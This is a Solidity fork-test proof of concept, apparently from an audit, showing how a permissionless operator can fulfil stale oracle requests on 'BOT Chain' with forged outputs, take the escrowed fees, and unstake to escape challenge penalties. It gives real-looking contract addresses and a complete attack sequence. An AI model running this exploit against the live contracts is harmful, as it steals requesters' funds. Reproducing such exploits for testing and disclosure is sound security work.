// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

// EX-271 — BOT Oracle stale-escrow permissionless operator exploit (BOT Chain, chain id 677).
// Fork test against fresh pin 35483527 (2026-12-30T02:20:42Z). Read-only local fork; no broadcast.
interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address) external;
    function deal(address, uint256) external;
    function warp(uint256) external;
}

interface IOperatorRegistry {
    function register(string calldata nodeEndpoint) external payable;
    function requestUnstake() external;
    function withdrawStake() external;
    function isActiveOperator(address a) external view returns (bool);
    function operators(address a) external view returns (uint256 stake, uint256 unstakeRequestedAt, string memory nodeEndpoint, bool listed);
    function minStake() external view returns (uint256);
    function unbondingPeriod() external view returns (uint256);
    function operatorCount() external view returns (uint256);
    function operatorList(uint256 i) external view returns (address);
}

interface IOracleCoordinator {
    function fulfill(uint256 requestId, bytes calldata output) external;
    function challenge(uint256 requestId) external payable;
    function resolveChallenge(uint256 requestId, bool challengerWins) external;
    function refundIfTimedOut(uint256 requestId) external;
    function requests(uint256 id) external view returns (
        address requester, bytes32 modelId, bytes32 inputHash, uint256 fee,
        address callbackContract, uint64 callbackGasLimit, uint64 createdAt,
        uint64 fulfilledAt, uint8 status, bytes32 outputHash, address operator, address challenger
    );
    function challengeBond() external view returns (uint256);
    function challengeWindow() external view returns (uint64);
    function requestTimeout() external view returns (uint64);
    function accruedProtocolFees() external view returns (uint256);
    function nextRequestId() external view returns (uint256);
    function owner() external view returns (address);
    function protocolFeeBps() external view returns (uint16);
    function treasury() external view returns (address);
}

contract Ex271ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant COORDINATOR = 0x9A39fc7A9385F820CC9820E291519762DA0720a3;
    address constant OPERATORS   = 0xfC059C84744843B1651bfa414D5500c0dF8Ca9D1;
    address constant OWNER       = 0xb8a5B87fbE0130717cE57d8C0fD7cD479227Dd03;
    address constant TREASURY    = 0xaf59B12ea11914A0373ffbb13FF8b03F8537C599;
    address constant ATTACKER    = address(0xA11CE);
    address constant CHALLENGER  = address(0xC4A1);

    uint256 constant PIN_BLOCK = 35483527;
    uint256 constant PIN_TS = 1798597242;

    IOperatorRegistry constant ops = IOperatorRegistry(OPERATORS);
    IOracleCoordinator constant coord = IOracleCoordinator(COORDINATOR);

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        vm.createSelectFork("https://rpc.botchain.ai", PIN_BLOCK);
    }

    function _req(uint256 id) internal view returns (
        address requester, bytes32 modelId, bytes32 inputHash, uint256 fee,
        address callbackContract, uint64 callbackGasLimit, uint64 createdAt,
        uint64 fulfilledAt, uint8 status, bytes32 outputHash, address operator, address challenger
    ) {
        return coord.requests(id);
    }

    function test_pinned_state_and_stale_requests() public {
        require(block.number == PIN_BLOCK, "pinned block");
        require(block.chainid == 677, "chain id");
        require(coord.nextRequestId() == 147, "nextRequestId");
        require(coord.protocolFeeBps() == 1000, "10% cut");
        require(coord.requestTimeout() == 3600, "timeout 1h");
        require(coord.challengeWindow() == 86400, "challengeWindow 24h");
        require(coord.challengeBond() == 0.01 ether, "bond 0.01 BOT");
        require(coord.accruedProtocolFees() == 70600000000000000, "accrued 0.0706 BOT");
        require(COORDINATOR.balance == 160600000000000000, "coordinator 0.1606 BOT");
        require(OPERATORS.balance == 100000000000000000, "operator stake 0.1 BOT");
        require(ops.minStake() == 0.1 ether, "minStake");
        require(ops.unbondingPeriod() == 3600, "unbonding 1h");
        require(ops.operatorCount() == 1, "one operator");
        require(ops.operatorList(0) == OWNER, "owner is operator");
        require(ops.isActiveOperator(OWNER), "owner active operator");
        require(coord.owner() == OWNER, "coordinator owner");
        require(coord.treasury() == TREASURY, "treasury");

        uint256 escrow = 0;
        for (uint256 id = 101; id <= 105; id++) {
            (
                address requester, , , uint256 fee, , , uint64 createdAt,
                uint64 fulfilledAt, uint8 status, , address operator,
            ) = _req(id);
            require(requester != address(0), "requester set");
            require(status == 0, "request Pending");
            require(fee == 18000000000000000, "fee 0.018 BOT");
            require(fulfilledAt == 0, "not fulfilled");
            require(operator == address(0), "no operator");
            require(block.timestamp > uint256(createdAt) + coord.requestTimeout(), "already timed out");
            escrow += fee;
        }
        require(escrow == 90000000000000000, "0.09 BOT escrow");
        require(COORDINATOR.balance == coord.accruedProtocolFees() + escrow, "balance reconciled");
        emit log_named_uint("pin_block", block.number);
        emit log_named_uint("pin_timestamp", block.timestamp);
        emit log_named_uint("coordinator_balance_wei", COORDINATOR.balance);
        emit log_named_uint("accrued_protocol_fees_wei", coord.accruedProtocolFees());
        emit log_named_uint("stale_escrow_wei", escrow);
        emit log_named_uint("stale_request_count", 5);
    }

    function test_fresh_exploit_permissionless_operator_steals_stale_escrow() public {
        require(block.number == PIN_BLOCK, "pinned block");
        vm.deal(ATTACKER, 1 ether);
        uint256 base = ATTACKER.balance;
        uint256 coordBefore = COORDINATOR.balance;
        uint256 accruedBefore = coord.accruedProtocolFees();

        uint256 g0 = gasleft();
        vm.prank(ATTACKER);
        ops.register{value: 0.1 ether}("attacker-node-ex271");
        uint256 execGas = g0 - gasleft();
        require(ops.isActiveOperator(ATTACKER), "attacker permissionlessly active operator");
        require(ops.operatorCount() == 2, "operatorCount incremented");

        uint256 totalFeeReceived = 0;
        for (uint256 id = 101; id <= 105; id++) {
            (, , , uint256 feeBefore, , , , , uint8 statusBefore, , , ) = _req(id);
            require(statusBefore == 0, "Pending before");
            uint256 balBefore = ATTACKER.balance;
            uint256 g = gasleft();
            vm.prank(ATTACKER);
            coord.fulfill(id, bytes("attacker-forged-unverified-output"));
            execGas += g - gasleft();
            (
                , , , uint256 fee, , , , uint64 fulfilledAt, uint8 status,
                bytes32 outputHash, address operator,
            ) = _req(id);
            require(status == 1, "Fulfilled by attacker");
            require(operator == ATTACKER, "operator recorded is attacker");
            require(fee == feeBefore, "fee unchanged");
            require(fulfilledAt == uint64(block.timestamp), "fulfilledAt set");
            require(outputHash == keccak256(bytes("attacker-forged-unverified-output")), "forged output stored");
            uint256 paid = fee - (fee * 1000) / 10000;
            require(ATTACKER.balance - balBefore == paid, "attacker receives 90% fee");
            totalFeeReceived += paid;
        }
        require(totalFeeReceived == 81000000000000000, "0.081 BOT stolen fees");
        require(coordBefore - COORDINATOR.balance == 0.081 ether, "coordinator outflow = 0.081 BOT");
        require(coord.accruedProtocolFees() - accruedBefore == 0.009 ether, "10% cut accrues 0.009 BOT");
        require(COORDINATOR.balance == coord.accruedProtocolFees(), "all remaining balance is accrued fees");

        uint256 g2 = gasleft();
        vm.prank(ATTACKER);
        ops.requestUnstake();
        vm.warp(block.timestamp + ops.unbondingPeriod());
        vm.prank(ATTACKER);
        ops.withdrawStake();
        execGas += g2 - gasleft();

        (uint256 stakeAfter, uint256 unstakeAt, , bool listedAfter) = ops.operators(ATTACKER);
        require(stakeAfter == 0, "stake recovered");
        require(unstakeAt != 0, "unstake requested");
        require(listedAfter, "listed remains true");
        require(ATTACKER.balance == base + totalFeeReceived, "net value gain = 0.081 BOT before gas");
        uint256 gasCost = execGas * 20 gwei;
        require(totalFeeReceived > gasCost, "profit positive after 20 gwei gas");
        emit log_named_uint("stolen_fees_wei", totalFeeReceived);
        emit log_named_uint("exec_gas_used", execGas);
        emit log_named_uint("gas_cost_wei_at_20gwei", gasCost);
        emit log_named_uint("net_profit_wei_before_usd", totalFeeReceived - gasCost);
        emit log_named_uint("withdraw_timestamp", block.timestamp);
    }

    function test_negative_control_non_operator_cannot_fulfill_and_refund_races() public {
        vm.prank(ATTACKER);
        (bool ok, ) = address(coord).call(abi.encodeWithSignature("fulfill(uint256,bytes)", 101, bytes("x")));
        require(!ok, "non-operator fulfill must revert");
        // Permissionless timeout refund is the competing public path (race risk).
        vm.prank(CHALLENGER);
        coord.refundIfTimedOut(101);
        (, , , , , , , , uint8 status, , , ) = _req(101);
        require(status == 2, "refunded");
        // After one refund only 4 stale requests remain; exploit scope shrinks.
        (, , , , , , , , uint8 status102, , , ) = _req(102);
        require(status102 == 0, "102 still pending");
    }

    function test_challenge_escape_after_unbonding() public {
        vm.deal(ATTACKER, 1 ether);
        vm.deal(CHALLENGER, 1 ether);
        vm.prank(ATTACKER);
        ops.register{value: 0.1 ether}("attacker-node-ex271");
        vm.prank(ATTACKER);
        coord.fulfill(101, bytes("forged"));
        (address requester, , , uint256 fee, , , , uint64 fulfilledAt, uint8 status, , , ) = _req(101);
        require(status == 1, "Fulfilled");
        uint256 requesterBefore = requester.balance;

        vm.prank(CHALLENGER);
        coord.challenge{value: 0.01 ether}(101);
        (, , , , , , , , status, , , ) = _req(101);
        require(status == 3, "Disputed");

        vm.prank(ATTACKER);
        ops.requestUnstake();
        vm.warp(block.timestamp + 3600);
        vm.prank(ATTACKER);
        ops.withdrawStake();
        (uint256 stakeAfter, , , ) = ops.operators(ATTACKER);
        require(stakeAfter == 0, "operator stake withdrawn while disputed");
        require(block.timestamp <= uint256(fulfilledAt) + coord.challengeWindow(), "still inside 24h challenge window");

        vm.prank(OWNER);
        coord.resolveChallenge(101, true);
        (, , , , , , , , status, , , ) = _req(101);
        require(status == 4, "Resolved");
        require(requester.balance == requesterBefore, "requester refund capped at zero stake");
        require(ATTACKER.balance >= 1 ether - 0.1 ether + fee * 9 / 10 + 0.1 ether, "operator kept fee + recovered stake");
        emit log_named_uint("unstaked_while_disputed_wei", 0.1 ether);
        emit log_named_uint("requester_refund_wei", 0);
    }
}
